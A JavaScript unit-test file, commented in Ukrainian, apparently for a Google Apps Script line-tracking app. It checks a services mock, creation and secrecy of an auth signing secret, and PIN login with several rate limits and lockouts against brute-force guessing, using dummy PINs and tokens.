    assert.throws(() => I.addSpreadsheet({ id: 'погане імʼя' }), /некоректний id/);
    // таблицю видалено → як невідома; той самий id можна завести знову
    book.remove();
    assert.throws(() => g.SpreadsheetApp.openById('BOOK_one-1'), /Document BOOK_one-1 is missing/);
    assert.equal(I.spreadsheetById('BOOK_one-1'), null);
    assert.deepEqual(I.spreadsheets(), []);
    const again = I.addSpreadsheet({ id: 'BOOK_one-1', access: false });
    assert.equal(again.access(), false);
    assert.deepEqual(again.sheetNames(), ['Аркуш1']);
    assert.throws(() => g.SpreadsheetApp.openById('BOOK_one-1'), /You do not have permission/, 'нова таблиця з тим самим id — уже не «видалена»');
    again.setAccess(true);
    assert.equal(g.SpreadsheetApp.openById('BOOK_one-1').getSheets().length, 1);
    assert.match(I.addSpreadsheet().id, /^1MOCKbook\d+$/, 'id за замовчуванням');
  });

  test('блокування скрипту — одне на виконання: вкладений tryLock вдається, releaseLock звільняє повністю; види блокувань окремі', () => {
    const { globals: g, inspect: I } = createGasMock({ now: NOW });
    const a = g.LockService.getScriptLock(), b = g.LockService.getScriptLock();
    assert.equal(a.tryLock(10), true);
    assert.equal(a.hasLock(), true);
    assert.equal(b.hasLock(), true, 'той самий замок');
    assert.equal(b.tryLock(10), true, 'це виконання його вже тримає');
    b.releaseLock();
    assert.equal(a.hasLock(), false, 'як у справжньому сервісі: releaseLock звільняє блокування цілком, а не «один рівень»');
    assert.equal(I.lock.held(), false);
    // «чужий» процес: лише свій вид блокування
    I.lock.hold('user');
    assert.equal(g.LockService.getUserLock().tryLock(1), false);
    assert.equal(a.tryLock(1), true, 'блокування скрипту вільне');
    assert.equal(I.lock.held('script'), true);
    assert.equal(I.lock.held('user'), false);
    assert.equal(I.lock.held('document'), false);
    assert.equal(I.lock.held(), true);
    a.releaseLock();
    I.lock.release('user');
    assert.equal(g.LockService.getUserLock().tryLock(1), true);
    assert.deepEqual(I.lock.attempts.map((x) => x.kind + ':' + x.granted), ['script:true', 'script:true', 'user:false', 'script:true', 'user:true']);
    assert.throws(() => I.lock.hold('nope'), /невідомий вид блокування/);
  });
});

/* ================================================================== v1.2: секрет підпису */

describe('AUTH_SECRET: секрет підпису токенів і хешів PIN', () => {
  test('створюється сам за першої потреби (не лише в setup), стабільний, 64 hex; немає у відповідях, таблиці, журналі, вікнах', () => {
    const P = project({ ui: true });
    const props = P.G.PropertiesService.getScriptProperties();
    props.setProperty('API_TOKEN', 'tok-lazy-0123456789');     // таблицю ще не налаштовано: setup не запускали
    assert.equal(P.I.properties().AUTH_SECRET, undefined);
    assert.equal(P.post({ action: 'ping' }).ok, true);
    assert.equal(P.post({ action: 'bootstrap', token: 'чужий' }).error, 'BAD_TOKEN');
    assert.equal(P.I.properties().AUTH_SECRET, undefined, 'запит без вірного токена секрету не створює');
    const answers = [P.ok(P.call('bootstrap'))];
    const secret = P.I.properties().AUTH_SECRET;
    assert.match(secret, /^[0-9a-f]{64}$/);
    assert.equal(P.G.gasEnv_().secret, secret, 'gasEnv_().secret — той самий секрет');
    assert.equal(P.I.lock.held(), false, 'блокування після створення звільнено');
    // далі не змінюється: запити, setup (двічі), задачі, меню
    const s1 = J(P.G.setup());
    assert.ok(!s1.generated.some((x) => /секрет|secret/i.test(x)), 'у «Згенеровано» — лише токен і PIN');
    props.setProperty('API_TOKEN', 'tok-lazy-0123456789');
    configure(P);
    P.save('staff', { id: 'S2', name: 'Ірина Майстер', role: 'manager', pin: '2580', email: 'master@example.com' });
    const lg = P.ok(login(P, 'S2', '2580'));
    answers.push(s1, J(P.G.setup()), lg, P.ok(P.call('ping')), P.ok(P.call('bootstrap')), P.ok(P.admin('bootstrap')),
      P.ok(as(P, lg.token, 'bootstrap')), P.ok(P.admin('settings_save', { values: { company: 'ТОВ «Секрет»' } })),
      P.admin('staff_sync'), login(P, 'S2', '0000'), J(P.G.hourlyJob()), J(P.G.dailyJob()), J(P.G.showSecrets()), J(P.G.seedDemoData()),
      J(P.G.syncStaffNow()), J(P.G.connectStaffRef('не адреса')), P.ok(P.admin('digest_preview')), P.ok(P.admin('notices')));
    assert.equal(P.I.properties().AUTH_SECRET, secret, 'секрет стабільний');
    assert.deepEqual(Object.keys(P.I.properties()).sort(), ['ADMIN_PIN', 'API_TOKEN', 'AUTH_SECRET', 'DAILY_TRIGGER', 'LAST_DAILY'], 'єдина нова властивість скрипту — AUTH_SECRET');
    // ніде не показується
    answers.forEach((a, i) => assert.ok(!JSON.stringify(a).includes(secret), 'відповідь ' + i));
    assert.ok(!JSON.stringify(P.I.ui.alerts).includes(secret), 'вікна меню (зокрема «Показати токен і PIN»)');
    assert.ok(P.I.ui.alerts.some((x) => x.title === 'Токен і PIN'));
    assert.ok(!P.I.logs.some((l) => l.text.includes(secret)), 'журнал виконання');
    assert.ok(!JSON.stringify(P.I.mails).includes(secret), 'листи');
    for (const name of P.I.sheetNames()) assert.ok(!JSON.stringify(P.I.sheet(name).values()).includes(secret), 'аркуш ' + name);
    for (const k of P.I.cache.keys()) assert.ok(!k.includes(secret) && !String(P.I.cache.get(k)).includes(secret), 'кеш');
    // у іншої таблиці — інший секрет
    assert.notEqual(ready().I.properties().AUTH_SECRET, secret);
  });

  test('некоректне значення замінюється новим; секрет видалили при підключеному довіднику → хеші PIN одразу перезаписано, старі входи скасовано', () => {
    const P = refReady();
    const props = P.G.PropertiesService.getScriptProperties();
    const s1 = P.I.properties().AUTH_SECRET, h1 = pinHashes(P);
    assert.equal(h1.length, 9);
    const tok = adminTokenOf(P, 'E-109');
    P.ok(as(P, tok, 'admin_check'));
    props.deleteProperty('AUTH_SECRET');
    const opens = P.I.calls.openById;
    P.ok(P.call('bootstrap'));                                   // перший-ліпший запит: новий секрет → синхронізація
    const s2 = P.I.properties().AUTH_SECRET;
    assert.match(s2, /^[0-9a-f]{64}$/);
    assert.notEqual(s2, s1);
    assert.equal(P.I.calls.openById, opens + 1, 'довідник перечитано одразу');
    const h2 = pinHashes(P);
    assert.equal(h2.length, 9);
    assert.ok(h2.every((h) => !h1.includes(h)), 'хеші PIN підписано новим секретом');
    assert.equal(as(P, tok, 'admin_check').error, 'ADMIN_REQUIRED', 'вхід, підписаний старим секретом, скасовано');
    assert.equal(P.ok(adminLogin(P, 'E-109', '7788')).admin, true, 'PIN діє й далі');
    assert.ok(P.I.logs.some((l) => /Створено новий AUTH_SECRET — персонал оновлено з довідника/.test(l.text)));
    P.ok(P.call('bootstrap'));
    assert.equal(P.I.calls.openById, opens + 1, 'наступні запити довідник не читають');
    // некоректне значення (хтось вписав власне): замінюється; саме значення в журнал не потрапляє
    props.setProperty('AUTH_SECRET', 'not-a-valid-secret-VALUE');
    P.ok(P.call('ping'));
    const s3 = P.I.properties().AUTH_SECRET;
    assert.match(s3, /^[0-9a-f]{64}$/);
    assert.notEqual(s3, s2);
    assert.ok(P.I.logs.some((l) => l.level === 'warn' && /AUTH_SECRET мала некоректний вигляд/.test(l.text)));
    assert.ok(!P.I.logs.some((l) => l.text.includes('not-a-valid-secret-VALUE')));
    assert.equal(P.ok(login(P, 'E-109', '7788')).level, 'pin');
    // секрет зник, а довідник саме недоступний: запит виконується, причина — в журналі й налаштуваннях; щогодинна задача надолужить
    P.ref.setAccess(false);
    props.deleteProperty('AUTH_SECRET');
    P.ok(P.call('bootstrap'));
    assert.match(P.I.properties().AUTH_SECRET, /^[0-9a-f]{64}$/);
    assert.ok(P.I.logs.some((l) => l.level === 'error' && /Створено новий AUTH_SECRET, але персонал із довідника не оновлено: .*немає доступу/.test(l.text)));
    assert.match(setting(P, 'staff_sync_note'), /^Не оновлено /);
    assert.equal(login(P, 'E-109', '7788', 'T-після-збою').error, 'BAD_PIN', 'хеші ще старі');
    P.ref.setAccess(true);
    assert.equal(J(P.G.hourlyJob()).staff_sync.updated, 0, 'хеші PIN перепідписано; зміна самого лише PIN у підсумку не видна');
    assert.equal(P.ok(login(P, 'E-109', '7788', 'T-після-збою')).level, 'pin');
    // у ручному режимі новий секрет нічого не читає
    const Q = ready();
    configure(Q);
    Q.G.PropertiesService.getScriptProperties().deleteProperty('AUTH_SECRET');
    Q.ok(Q.call('bootstrap'));
    assert.match(Q.I.properties().AUTH_SECRET, /^[0-9a-f]{64}$/);
    assert.equal(Q.I.calls.openById, undefined);
  });

  test('створення — під блокуванням скрипту: зайняте → LOCKED і секрету немає; створив інший запит — береться його секрет', () => {
    const P = ready();
    configure(P);
    const props = P.G.PropertiesService.getScriptProperties();
    props.deleteProperty('AUTH_SECRET');
    P.I.lock.hold();
    const r = P.call('bootstrap');
    assert.equal(r.error, 'LOCKED');
    assert.equal(r.message, LinesCore.ERR_MSG.LOCKED);
    assert.equal(P.I.properties().AUTH_SECRET, undefined, 'без блокування секрет не створюється');
    P.I.lock.release();
    P.ok(P.call('bootstrap'));
    const secret = P.I.properties().AUTH_SECRET;
    assert.match(secret, /^[0-9a-f]{64}$/);
    assert.equal(P.I.lock.held(), false);
    // секрет уже є — читання й вхід блокування не чекають
    P.I.lock.hold();
    P.ok(P.call('bootstrap'));
    P.I.lock.release();
    // поки цей запит чекав блокування, секрет створив інший запит → береться вже створений
    const other = 'ab'.repeat(32), real = P.G.LockService;
    props.deleteProperty('AUTH_SECRET');
    P.G.LockService = {
      getScriptLock() {
        const lk = real.getScriptLock();
        return { tryLock(ms) { if (!props.getProperty('AUTH_SECRET')) props.setProperty('AUTH_SECRET', other); return lk.tryLock(ms); },
          waitLock: (ms) => lk.waitLock(ms), releaseLock: () => lk.releaseLock(), hasLock: () => lk.hasLock() };
      }
    };
    try {
      assert.equal(P.G.gasEnv_().secret, other);
      assert.equal(P.G.AUTH_FRESH_, false, 'секрет створено не цим виконанням — синхронізація не потрібна');
    } finally { P.G.LockService = real; }
    assert.equal(P.I.properties().AUTH_SECRET, other);
    assert.equal(P.I.lock.held(), false);
  });
});

/* ================================================================== v1.2: особистий вхід */

describe('login: особистий вхід працівника з PIN', () => {
  const viaGet = (P, req) => JSON.parse(P.G.doGet({ parameter: { payload: JSON.stringify({ token: P.token, ...req }) } }).getContent());

  test('вірний PIN → токен; невірний → BAD_PIN; без PIN, без доступу, не зі списку; у пакеті — не можна; PIN перевіряється лише під блокуванням', () => {
    const P = refReady();
    const r = P.ok(login(P, 'E-101', '0427'));
    assert.equal(r.level, 'pin');
    assert.match(r.token, /^t1\|E-101\|\d+\|\d+\|pin\|[0-9a-f]{40}$/);
    assert.equal(r.staff.id, 'E-101');
    assert.equal(r.staff.name, refPerson('E-101').name);
    assert.deepEqual(r.caps, { use: true, admin: false });
    assert.equal(r.admin, false);
    assert.ok(Date.parse(r.exp) > Date.parse(NOW));
    assertClean(P, r, 'login');
    assert.equal(login(P, 'E-101', '0428').error, 'BAD_PIN');
    assert.equal(login(P, 'E-101', '427').error, 'BAD_PIN', 'без нуля на початку — інший PIN');
    assert.equal(login(P, 'E-101', '0428').message, LinesCore.ERR_MSG.BAD_PIN);
    assert.equal(P.ok(login(P, 'E-102', '2468')).level, 'pin', 'PIN, що в довіднику записаний числом');
    assert.equal(P.ok(login(P, 'E-104', '13572468')).level, 'pin', 'PIN із 8 цифр');
    assert.equal(P.ok(login(P, 'E-101', ' 0427 ')).level, 'pin', 'пробіли довкола PIN не заважають');
    assert.equal(login(P, 'E-101').error, 'PIN_REQUIRED');
    const none = P.ok(login(P, 'E-103'));
    assert.equal(none.level, 'none', 'у людини немає PIN (pin_policy = if_set)');
    assert.match(none.token, /\|none\|/);
    assert.equal(login(P, 'E-110', '9900').error, 'NO_ACCESS', 'активний, але без ролі для ліній');
    assert.equal(login(P, 'E-112', '4545').error, 'NOT_FOUND', 'звільнений');
    assert.equal(login(P, 'NOPE', '0427').error, 'NOT_FOUND');
    assert.equal(P.call('login', {}).ok, false);
    const mgr = P.ok(adminLogin(P, 'E-105', '1122'));
    assert.equal(mgr.admin, true);
    assert.deepEqual(mgr.caps, { use: true, admin: true });
    // резервний канал клієнта (GET) — та сама дія
    assert.equal(viaGet(P, { action: 'login', staff_id: 'E-107', pin: '5566', device: 'T1' }).level, 'pin');
    assert.equal(viaGet(P, { action: 'login', staff_id: 'E-107', pin: '5567', device: 'T1' }).error, 'BAD_PIN');
    // без токена доступу PIN не перевіряється взагалі
    assert.equal(P.post({ action: 'login', staff_id: 'E-101', pin: '0427' }).error, 'BAD_TOKEN');
    // у пакеті login не виконується (обмеження спроб обійти не можна)
    const b = P.ok(P.call('batch', { ops: [{ op_id: 1, action: 'login', staff_id: 'E-101', pin: '0427' }, { op_id: 2, action: 'login', staff_id: 'E-101', pin: '0000' }] }));
    assert.deepEqual(b.results.map((x) => x.error), ['BAD_REQUEST', 'BAD_REQUEST']);
    assert.match(b.results[0].message, /не можна надсилати в пакеті/);
    assert.doesNotMatch(JSON.stringify(b), /t1\|/);
    // вхід із PIN — під коротким блокуванням скрипту (перевірка лічильників, PIN і запис невдалої спроби — одна дія);
    // вхід без PIN блокування не бере
    const SHORT = [['script', 'tryLock', 5000, true]];
    let n0 = P.I.lock.attempts.length;
    assert.equal(P.ok(login(P, 'E-101', '0427')).level, 'pin');
    assert.deepEqual(P.I.lock.attempts.slice(n0).map((x) => [x.kind, x.method, x.timeoutMs, x.granted]), SHORT);
    n0 = P.I.lock.attempts.length;
    assert.equal(P.ok(login(P, 'E-103')).level, 'none');
    assert.equal(P.I.lock.attempts.length, n0);
    // блокування зайняте іншим запитом довше 5 с — PIN не перевіряється зовсім: ні вірний, ні невірний («спробуйте ще раз»)
    P.I.lock.hold();
    assert.equal(login(P, 'E-101', '0427').error, 'LOCKED');
    assert.equal(login(P, 'E-101', '0429').error, 'LOCKED');
    assert.equal(adminLogin(P, 'E-105', '1122').error, 'LOCKED');
    assert.equal(P.ok(login(P, 'E-103')).level, 'none', 'вхід без PIN не чекає');
    P.I.lock.release();
    assert.equal(P.ok(login(P, 'E-101', '0427')).level, 'pin');
    assert.equal(P.I.lock.held(), false);
    // вхід у «Керівництво» (scope: 'admin'): лише керівник, лише з PIN; звичайний вхід керівника прав не дає
    assert.match(mgr.token, /^t1\|E-105\|\d+\|\d+\|admin\|[0-9a-f]{40}$/);
    assert.equal(P.ok(as(P, mgr.token, 'admin_check')).ok, true);
    const onLine = P.ok(login(P, 'E-105', '1122'));
    assert.deepEqual([onLine.level, onLine.admin, onLine.scope], ['pin', false, 'use']);
    assert.equal(as(P, onLine.token, 'admin_check').error, 'ADMIN_REQUIRED', 'токен входу на лінії — не ключ до «Керівництва»');
    assert.equal(as(P, onLine.token, 'settings_save', { values: { pin_policy: 'off' } }).error, 'ADMIN_REQUIRED');
    assert.equal(adminLogin(P, 'E-101', '0427').error, 'NO_ACCESS');
    assert.equal(adminLogin(P, 'E-105').error, 'PIN_REQUIRED');
    assert.equal(adminLogin(P, 'E-105', '0000').error, 'BAD_PIN');
    // ручний режим (без довідника): PIN з аркуша «Персонал»
    const Q = ready();
    configure(Q);
    Q.save('staff', { id: 'S1', pin: '0427' });
    assert.equal(Q.ok(login(Q, 'S1', '0427')).level, 'pin');
    assert.equal(login(Q, 'S1', '0428').error, 'BAD_PIN');
    assert.equal(login(Q, 'E-101', '0427').error, 'NOT_FOUND');
  });

  test('підбір PIN: 5 невдалих спроб на людину з одного пристрою → RATE_LIMIT; той самий невірний PIN — один раз; успіх скидає лічильник; PIN немає ні в журналі, ні в кеші', () => {
    const P = refReady();
    const used = ['0427', '2468', '13572468', '1122', '0000'];
    const bad = (id, pin, device) => { used.push(pin); return login(P, id, pin, device); };
    // 5 різних невірних PIN з одного планшета
    for (let i = 0; i < 5; i++) assert.equal(bad('E-101', '100' + i, 'T1').error, 'BAD_PIN', 'спроба ' + (i + 1));
    const lim = login(P, 'E-101', '0427', 'T1');
    assert.equal(lim.error, 'RATE_LIMIT', 'навіть вірний PIN: перевірка обмеження — до перевірки PIN');
    assert.match(lim.message, /^Забагато невірних PIN — на цьому пристрої PIN цієї людини не перевіряється до \d\d:\d\d$/);
    assert.equal(lim.locked, false, 'коротка пауза одного планшета');
    assert.equal(Date.parse(lim.until), Date.parse(NOW) + 10 * MIN, 'до кінця десятихвилинного вікна');
    assert.equal(adminLogin(P, 'E-101', '0427', 'T1').error, 'RATE_LIMIT');
    assert.equal(bad('E-101', '1005', 'T1').error, 'RATE_LIMIT');
    assert.equal(viaGet(P, { action: 'login', staff_id: 'E-101', pin: '0427', device: 'T1' }).error, 'RATE_LIMIT', 'резервний канал — те саме обмеження');
    // інша людина на тому самому планшеті й та сама людина на іншому — працюють
    assert.equal(P.ok(login(P, 'E-102', '2468', 'T1')).level, 'pin');
    assert.equal(P.ok(login(P, 'E-101', '0427', 'T2')).level, 'pin');
    // запит без PIN підбором бути не може — не обмежується
    assert.equal(P.ok(login(P, 'E-103', undefined, 'T1')).level, 'none');
    assert.equal(login(P, 'E-101', undefined, 'T1').error, 'PIN_REQUIRED');
    // той самий невірний PIN (напр. планшет повторює запит) — рахується один раз
    for (let i = 0; i < 20; i++) assert.equal(login(P, 'E-104', '0000', 'T3').error, 'BAD_PIN');
    assert.equal(P.ok(login(P, 'E-104', '13572468', 'T3')).level, 'pin');
    // вдалий вхід скидає лічильник пари «людина + пристрій»
    for (let i = 0; i < 4; i++) assert.equal(bad('E-105', '200' + i, 'T4').error, 'BAD_PIN');
    assert.equal(P.ok(login(P, 'E-105', '1122', 'T4')).level, 'pin');
    for (let i = 0; i < 4; i++) assert.equal(bad('E-105', '300' + i, 'T4').error, 'BAD_PIN');
    assert.equal(P.ok(login(P, 'E-105', '1122', 'T4')).level, 'pin', 'після успішного входу відлік почався заново');
    // відповіді «не зі списку» / «немає доступу» лічильників не чіпають
    for (let i = 0; i < 30; i++) assert.equal(bad('NOPE', '400' + (i % 10), 'T5').error, 'NOT_FOUND');
    for (let i = 0; i < 30; i++) assert.equal(bad('E-110', '500' + (i % 10), 'T5').error, 'NO_ACCESS');
    // PIN (ні вірний, ні невірний) не потрапляє в журнал виконання; у кеші — лише ключовані відбитки
    const logText = P.I.logs.map((l) => l.text).join('\n');
    for (const pin of used) assert.ok(!pinInText(logText, pin), 'PIN ' + pin + ' у журналі');
    const keys = P.I.cache.keys();
    assert.ok(keys.length >= 3);
    let marks = 0;
    for (const k of keys) {
      assert.match(k, /^(fl_lg_[0-9a-f]{32}|fl_ls_[0-9a-f]{32}|fl_lg_all|fl_lg_long|fl_ref_n)$/, k + ': ключ — хеш, без ID людини й назви пристрою');
      const v = P.I.cache.get(k);
      if (v === null) continue;                                  // лічильник скинуто вдалим входом
      assert.match(v, CACHE_VALUE_RE, 'у кеші — лічильник і відбитки невдалих спроб');
      assert.equal(/"m":/.test(v), /^fl_(ls_|lg_long)/.test(k), k + ': перелік відбитків — лише в «довгих» лічильниках');
      const last = JSON.parse(v).last;
      if (!last) continue;
      marks++;
      // відбиток — ключований (секретом): це не PIN і не його простий хеш
      for (const pin of used) {
        assert.notEqual(last, pin);
        assert.ok(LinesCore.sha256(pin).indexOf(last) !== 0 && LinesCore.sha256('pin:' + pin).indexOf(last) !== 0, 'простий хеш PIN у кеші');
      }
    }
    assert.ok(marks >= 1, 'відбиток останньої невдалої спроби є (E-101 / T1)');
    // загальний лічильник: 5 (E-101) + 1 (двадцять однакових спроб E-104) + 4 + 4 (E-105); «не зі списку» й «немає доступу» — не рахуються
    assert.equal(JSON.parse(P.I.cache.get('fl_lg_all')).n, 14);
    assert.equal(JSON.parse(P.I.cache.get('fl_lg_long')).n, 14, '«довгий» лічильник на всіх — стільки ж різних пар «людина + невірний PIN»');
    assert.equal(P.I.lock.held(), false);
    // через 10 хвилин обмеження знято
    P.advance(10 * MIN + 1000);
    assert.equal(P.ok(login(P, 'E-101', '0427', 'T1')).level, 'pin');
  });

  test('підбір PIN: 15 різних невірних PIN на людину за 6 годин → пауза до кінця вікна (locked, until), лист керівникам; повтор того самого PIN не рахується; пауза минає сама', () => {
    const P = refReady();
    P.ok(P.admin('settings_save', { values: { manager_emails: 'boss@example.com' } }));
    const t0 = P.I.clock.now().getTime();
    // зміна пристрою не допомагає: 15 різних невірних PIN на людину (по три з пʼяти планшетів, паузи планшета не настає)
    for (let i = 0; i < 15; i++) {
      assert.equal(login(P, 'E-101', String(5000 + i), 'пристрій-' + (i % 5)).error, 'BAD_PIN', 'спроба ' + (i + 1));
      if (i < 14) assert.equal(P.I.mails.length, 0, 'до порогу листів немає');
    }
    // далі PIN цієї людини не перевіряється — навіть вірний і з нового пристрою
    const lim = login(P, 'E-101', '0427', 'новий пристрій');
    assert.equal(lim.error, 'RATE_LIMIT');
    assert.equal(lim.locked, true, 'планшет за цією ознакою пускає людину працювати без підтвердження');
    assert.equal(Date.parse(lim.until), t0 + 6 * HOUR, 'пауза — до кінця шестигодинного вікна від першої невірної спроби');
    assert.match(lim.message, /^Вхід із PIN для цієї людини призупинено до \d\d:\d\d — забагато невірних PIN$/);
    assert.equal(viaGet(P, { action: 'login', staff_id: 'E-101', pin: '0427', device: 'T9' }).locked, true, 'резервний канал — те саме');
    assert.equal(P.ok(login(P, 'E-102', '2468', 'новий пристрій')).level, 'pin', 'інших людей не зачеплено');
    assert.equal(login(P, 'E-101', undefined, 'T1').error, 'PIN_REQUIRED', 'без PIN вхід не відкрився');
    // лінія не зупиняється: запис людини на паузі приймається з позначкою «Не підтверджено»
    P.save('lines', { id: 'L1', name: 'Лінія 1' });
    const ev = P.ok(P.call('event', { line_id: 'L1', state: 'run', staff_id: 'E-101', operator: refPerson('E-101').name }));
    assert.equal(ev.event.auth, 'unverified');
    // лист керівникам: хто, чому, до коли, що робити; жодного PIN
    assert.equal(P.I.mails.length, 1);
    const m = P.I.mails[0];
    assert.equal(m.subject, 'Вхід із PIN призупинено — ' + refPerson('E-101').name);
    assert.ok(m.to.includes('boss@example.com'));
    for (const body of [m.htmlBody, m.body]) {
      assert.ok(body.includes(refPerson('E-101').name));
      assert.match(body, /15 різних невірних PIN за 6 год/);
      assert.match(body, /Облік ліній → Зняти паузи входу/);
      assert.match(body, /Не підтверджено/);
      for (const pin of REF_PINS) assert.ok(!pinInText(body, pin), 'PIN у листі');
      for (let i = 0; i < 15; i++) assert.ok(!pinInText(body, String(5000 + i)), 'невірний PIN у листі');
    }
    const n = P.rows('notices').filter((x) => /^lock:/.test(x['Ключ']));
    assert.equal(n.length, 1);
    assert.equal(n[0]['Тип'], 'Безпека входу');
    assert.match(n[0]['Ключ'], /^lock:staff:\d{4}-\d\d-\d\d:[0-3]$/);
    assert.equal(n[0]['Статус'], 'Надіслано');
    assert.equal(n[0]['Кому'].replace(/\s/g, ''), m.to);
    // нові спроби під паузою нічого не додають: ні листів, ні відліку
    for (let i = 0; i < 5; i++) assert.equal(login(P, 'E-101', String(5100 + i), 'ще-' + i).error, 'RATE_LIMIT');
    assert.equal(P.I.mails.length, 1);
    // той самий невірний PIN з різних планшетів для людини рахується один раз — до паузи не доводить
    for (let i = 0; i < 40; i++) assert.equal(login(P, 'E-104', '0000', 'd' + i).error, 'BAD_PIN');
    assert.equal(P.ok(login(P, 'E-104', '13572468', 'кабінет')).level, 'pin');
    // через 10 хвилин пауза людини ще діє (це не пауза планшета), через 6 годин — минає сама
    P.advance(10 * MIN + 1000);
    assert.equal(login(P, 'E-101', '0427', 'новий пристрій').locked, true);
    P.advance(6 * HOUR - 10 * MIN);
    assert.equal(P.ok(login(P, 'E-101', '0427', 'новий пристрій')).level, 'pin');
    assert.equal(P.I.lock.held(), false);
    const logText = P.I.logs.map((l) => l.text).join('\n');
    assert.match(logText, /Пауза входу після невірних PIN: PIN працівника/);
    assert.ok(!logText.includes(refPerson('E-101').name) && !logText.includes('E-101'), 'у журналі виконання — без імен і кодів людей');
  });

  test('підбір PIN: пауза вже в трьох людей → окремий лист «схоже на підбір»; не більше одного листа кожного виду на чверть доби; меню «Зняти паузи входу»', () => {
    const P = refReady({ ui: true });
    P.ok(P.admin('settings_save', { values: { manager_emails: 'boss@example.com' } }));
    const lockOut = (id, base) => { for (let i = 0; i < 15; i++) assert.equal(login(P, id, String(base + i), id + '-' + (i % 5)).error, 'BAD_PIN', id + ' ' + i); };
    lockOut('E-101', 5000);
    assert.deepEqual(P.I.mails.map((x) => x.subject), ['Вхід із PIN призупинено — ' + refPerson('E-101').name]);
    lockOut('E-102', 6000);
    assert.equal(P.I.mails.length, 1, 'друга людина за ту саму чверть доби — без нового листа');
    lockOut('E-104', 7000);
    assert.equal(P.I.mails.length, 2);
    const many = P.I.mails[1];
    assert.equal(many.subject, 'Схоже на підбір PIN: вхід призупинено вже у 3 людей');
    assert.match(many.body, /токен доступу/);
    lockOut('E-105', 8000);
    assert.equal(P.I.mails.length, 2, 'і четверта — теж без листа');
    for (const mail of P.I.mails) for (const pin of REF_PINS) assert.ok(!pinInText(mail.htmlBody + mail.body, pin));
    // керівник на паузі в «Керівництво» не ввійде, решта керівників і аварійний PIN — працюють
    assert.equal(login(P, 'E-105', '1122', 'кабінет').locked, true);
    assert.equal(P.ok(as(P, adminTokenOf(P, 'E-109'), 'admin_check')).ok, true);
    assert.equal(P.ok(P.admin('admin_check')).ok, true, 'аварійний PIN власника має власні лічильники');
    // меню «Зняти паузи входу»
    const r = J(P.G.unlockLogins());
    assert.equal(r.ok, true);
    const a = P.I.ui.alerts[P.I.ui.alerts.length - 1];
    assert.equal(a.title, 'Паузи входу');
    assert.match(a.prompt, /^Паузи входу знято/);
    for (const id of ['E-101', 'E-102', 'E-104', 'E-105']) assert.equal(P.ok(login(P, id, refPerson(id).pin, 'кабінет')).level, 'pin', id);
    assert.deepEqual(P.I.cache.keys().filter((k) => /^fl_(ls_|lk_n|lg_all|lg_long|ref_n)/.test(k) && P.I.cache.get(k) !== null), [], 'лічильники людей і загальні — обнулено');
    // наступної чверті доби — знову по одному листу кожного виду
    P.advance(6 * HOUR + 1000);
    lockOut('E-106', 9000);
    assert.equal(P.I.mails.length, 3);
    assert.equal(P.I.mails[2].subject, 'Вхід із PIN призупинено — ' + refPerson('E-106').name);
    assert.equal(P.I.lock.held(), false);
  });

  test('підбір PIN: 100 невдалих спроб на всіх разом за 10 хвилин — коротка пауза для всіх; лист не надіслався — вхід і пауза працюють', () => {
    const P = refReady();
    // загальний ліміт: потік запитів з одним невірним PIN з різних пристроїв (людина на паузу не потрапляє)
    for (let i = 0; i < 99; i++) assert.equal(login(P, 'E-109', '7000', 'd' + i).error, 'BAD_PIN');
    assert.equal(P.ok(login(P, 'E-111', '1212', 'ще один')).level, 'pin', '99 невдалих спроб — ще працює');
    assert.equal(login(P, 'E-109', '7000', 'd99').error, 'BAD_PIN');          // сота
    const lim = login(P, 'E-111', '1212', 'ще один');
    assert.equal(lim.error, 'RATE_LIMIT', 'загальний ліміт: навіть вірний PIN і новий пристрій');
    assert.equal(lim.locked, false, 'коротка пауза для всіх (потік запитів), а не «довга»');
    assert.match(lim.message, /^Забагато невдалих спроб входу — PIN не перевіряється до \d\d:\d\d$/);
    assert.equal(Date.parse(lim.until), Date.parse(NOW) + 10 * MIN);
    assert.equal(login(P, 'E-109', '7788', 'кабінет').error, 'RATE_LIMIT');
    assert.equal(P.ok(login(P, 'E-103', undefined, 'ще один')).level, 'none', 'вхід без PIN не обмежується');
    assert.equal(P.ok(P.call('bootstrap')).ok, true, 'планшети працюють');
    assert.equal(P.ok(P.admin('admin_check')).ok, true, 'аварійний PIN власника має власні лічильники');
    assert.equal(P.I.mails.length, 0);
    P.advance(10 * MIN + 1000);
    assert.equal(P.ok(login(P, 'E-111', '1212', 'ще один')).level, 'pin');
    assert.equal(P.ok(login(P, 'E-109', '7788', 'кабінет')).level, 'pin');
    // лист про паузу не надіслався (збій під час надсилання) — сама пауза й відповіді від цього не залежать
    const Q = refReady();
    for (let i = 0; i < 14; i++) assert.equal(login(Q, 'E-101', String(5000 + i), 'p' + (i % 5)).error, 'BAD_PIN');
    Q.G.deliver_ = () => { throw new Error('збій пошти'); };
    assert.equal(login(Q, 'E-101', '5014', 'p4').error, 'BAD_PIN', 'пʼятнадцята спроба');
    assert.equal(login(Q, 'E-101', '0427', 'p0').locked, true);
    assert.equal(Q.I.mails.length, 0);
    assert.match(Q.I.logs.map((l) => l.text).join('\n'), /Лист про паузу входу не надіслано: збій пошти/);
    assert.equal(Q.I.lock.held(), false);
  });

  test('підбір PIN «потроху в кожного»: 80 різних невірних PIN на всіх разом за 6 годин → пауза перевірки PIN для всіх (locked), лист; робота не зупиняється', () => {
    const P = refReady({ ui: true });
    P.ok(P.admin('settings_save', { values: { manager_emails: 'boss@example.com' } }));
    P.save('lines', { id: 'L1', name: 'Лінія 1' });
    const t0 = P.I.clock.now().getTime();
    const ids = ['E-101', 'E-102', 'E-104', 'E-105', 'E-106', 'E-107', 'E-109', 'E-111'];
    // по 10 різних невірних PIN у кожного з восьми людей: до паузи людини (15) ніхто не доходить, пристрої щоразу різні,
    // спроби розтягнуто в часі — коротких лімітів теж не зачеплено. Жодна з «особистих» перевірок такого не помітила б
    let k = 0;
    for (let round = 0; round < 10; round++) {
      for (const id of ids) {
        assert.equal(P.I.mails.length, 0, 'до порогу листів немає');
        assert.equal(login(P, id, String(3000 + round), 'g' + (++k)).error, 'BAD_PIN', id + ' / ' + round);
      }
      P.advance(11 * MIN);
    }
    const lim = login(P, 'E-101', '0427', 'новий пристрій');
    assert.deepEqual([lim.error, lim.locked], ['RATE_LIMIT', true], 'далі PIN не перевіряється ні в кого — навіть вірний');
    assert.equal(Date.parse(lim.until), t0 + 6 * HOUR, 'до кінця шестигодинного вікна від першої невірної спроби');
    assert.match(lim.message, /^Перевірку PIN призупинено для всіх до \d\d:\d\d — забагато невірних PIN$/);
    assert.equal(login(P, 'E-111', '1212', 'ще один').locked, true);
